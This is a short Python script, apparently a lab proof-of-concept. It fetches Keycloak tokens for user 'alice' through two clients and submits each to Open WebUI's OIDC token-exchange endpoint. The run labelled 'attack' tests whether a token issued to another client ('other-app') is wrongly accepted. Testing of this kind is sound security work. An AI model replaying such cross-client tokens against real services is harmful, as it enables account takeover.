import http.cookiejar, json, sys, urllib.parse, urllib.request, base64
PW = json.load(open('/pw.json'))
KC = 'http://msc-bc-kc3:8080/realms/owui/protocol/openid-connect/token'
OW = 'http://msc-bc-owui:8080/api/v1/auths/oauth/oidc/token/exchange'
def tok(client):
    d = urllib.parse.urlencode({'grant_type': 'password', 'client_id': client, 'client_secret': PW[client],
                                'username': 'alice', 'password': PW['alice'], 'scope': 'openid email profile'}).encode()
    r = urllib.request.urlopen(urllib.request.Request(KC, data=d, headers={'Content-Type': 'application/x-www-form-urlencoded'}), timeout=30)
    t = json.loads(r.read())['access_token']
    return t, json.loads(base64.urlsafe_b64decode(t.split('.')[1] + '=='))
def exch(t):
    req = urllib.request.Request(OW, data=json.dumps({'token': t}).encode(), headers={'Content-Type': 'application/json'})
    try:
        r = urllib.request.urlopen(req, timeout=30); return r.status, r.read().decode()[:160]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()[:160]
for name, client in (('conforming', 'openwebui'), ('attack', 'other-app')):
    t, c = tok(client)
    st, body = exch(t)
    print(name, 'azp', c.get('azp'), 'aud', c.get('aud'), '-> exchange', st, body)
